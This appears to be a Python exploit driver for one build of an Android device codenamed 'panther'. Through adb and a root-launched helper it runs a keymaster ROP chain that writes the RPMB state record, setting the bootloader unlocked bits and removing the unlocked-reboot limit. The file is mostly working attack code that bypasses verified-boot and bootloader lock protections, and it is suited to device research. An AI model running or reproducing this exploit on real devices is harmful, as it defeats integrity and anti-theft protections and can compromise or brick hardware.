#!/usr/bin/env python3
"""Panther-only unlock with EnforceBootCountLimit bypass (no boot/vbmeta/system writes).

Writes the 0xA28-byte RPMB OVR0 state record (RPMB 0x1800) via the proven
keymaster64 ROP:
  +0x08  state bitfield: sets bit0 (unlocked) then bit1 (critical unlocked),
         preserving all other bits (e.g. 0x6014 -> 0x6015 -> 0x6017,
         or 0x601c -> 0x601d -> 0x601f on verity-enabled units)
  +0x9f8 unlocked-reboot-count: 1 -> 0 (Unlimited; BTMK sector 4 offset 0x1f8)

Read-only preflight verifies stock boot/vbmeta/system hashes (from q3_builds.json
for build 4183210031400610) and OVR0 pre-state. Works with any panther unit on
this build; auto-detects the connected adb device (or --serial / ANDROID_SERIAL).
On any write verification failure, the ROP attempts to revert the OVR0 sectors.
"""
import argparse
import json
import os
import struct
import subprocess
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import rop_unlock

PORT = 39527
TMP = '/tmp/opencode/panther_partitions'
BUILD = '4183210031400610'


def load_expected():
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'assets', 'q3_builds.json')
    with open(path) as f:
        entry = json.load(f)['builds'][BUILD]
    return {
        'boot_a': entry['boot_stock_sha256'],
        'vbmeta_a': entry['vbmeta_ota_sha256'],
        'system_a': entry['system_stock_sha256'],
    }


def adb(serial, *args):
    cmd = ['adb']
    if serial:
        cmd += ['-s', serial]
    return subprocess.check_output(cmd + list(args), text=True).strip()


def detect_serial():
    env = os.environ.get('ANDROID_SERIAL')
    if env:
        return env
    out = subprocess.check_output(['adb', 'devices'], text=True)
    ready = []
    for line in out.splitlines()[1:]:
        parts = line.split()
        if len(parts) >= 2 and parts[1] == 'device':
            ready.append(parts[0])
    if len(ready) == 1:
        return ready[0]
    if not ready:
        raise RuntimeError('No authorized adb device found. Pass --serial <serial>.')
    raise RuntimeError('Multiple authorized adb devices (%s). Pass --serial <serial>.'
                       % ', '.join(ready))


def preflight(serial):
    def prop(key):
        return adb(serial, 'shell', 'getprop', key)
    assert prop('ro.product.device') == 'panther', 'not panther'
    assert prop('ro.build.version.incremental') == BUILD, 'unsupported build'
    slot = prop('ro.boot.slot_suffix')
    assert slot in ('_a', '_b'), 'unexpected slot %r' % slot
    assert prop('ro.boot.flash.locked') == '1', 'already unlocked?'
    assert prop('ro.boot.verifiedbootstate') == 'green', 'not green?'
    hash_cmd = 'sha256sum /dev/block/by-name/boot%s /dev/block/by-name/vbmeta%s /dev/block/mapper/system%s' % (
        slot, slot, slot)
    out = adb(serial, 'shell', 'su -c ' + repr(hash_cmd))
    print('[=] sha256sum output:', flush=True)
    for line in out.splitlines():
        print('    %s' % line, flush=True)
    hashes = {}
    for line in out.splitlines():
        parts = line.split()
        if (len(parts) < 2 or len(parts[0]) != 64
                or any(c not in '0123456789abcdefABCDEF' for c in parts[0])):
            continue
        name = parts[1].lstrip('*').rsplit('/', 1)[-1]
        hashes[name] = parts[0].lower()
    expected = load_expected()
    for part, want in expected.items():
        got = hashes.get(part)
        if got is None:
            raise RuntimeError('could not read/parse SHA-256 for %s; sha256sum output: %r'
                               % (part, out[-1000:]))
        if got != want.lower():
            raise RuntimeError('stock hash mismatch for %s: %s != %s' % (part, got, want))
    print('[+] preflight OK: panther %s slot %s locked/green, stock hashes intact'
          % (BUILD, slot), flush=True)


def dump_fn(serial):
    adb(serial, 'shell', 'su -c ' + repr(
        'rm -f /data/local/tmp/rpmb_dump.bin; /data/local/tmp/rpmb_dump 8192 >/dev/null 2>&1'))
    dst = os.path.join(TMP, 'rpmb_dump_bypass.bin')
    os.makedirs(TMP, exist_ok=True)
    subprocess.check_call(['adb', '-s', serial, 'pull', '/data/local/tmp/rpmb_dump.bin', dst],
                          stdout=subprocess.DEVNULL)
    return open(dst, 'rb').read()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--serial', default=None, help='adb serial (default: auto-detect single device)')
    args = ap.parse_args()
    serial = args.serial or detect_serial()
    print('[*] target device: %s' % serial, flush=True)
    preflight(serial)
    rop_unlock.init_tw('./tw')
    # Ensure cc_passthrough is running and TCP-forwarded.
    adb(serial, 'shell', 'su -c ' + repr(
        'pkill -x cc_passthrough 2>/dev/null; sleep 0.3; setsid /data/local/tmp/cc_passthrough %d '
        '>/data/local/tmp/cc_pt_stdout.log 2>&1 < /dev/null &' % PORT))
    time.sleep(2)
    subprocess.check_call(['adb', '-s', serial, 'forward', 'tcp:%d' % PORT, 'tcp:%d' % PORT])
    tcp = rop_unlock.TcpIkm(port=PORT)
    hit = rop_unlock.do_stage0(tcp)
    print('[+] stage-0', {k: hex(v) for k, v in hit.items()}, flush=True)
    res = rop_unlock.perform_bypass_unlock(tcp, hit, lambda: dump_fn(serial))
    print('[+] RESULT', res, flush=True)
    print('[+] Next: rb_bl bootloader; verify getvar unlocked=yes; erase metadata userdata vision misc; fastboot reboot', flush=True)


if __name__ == '__main__':
    main()
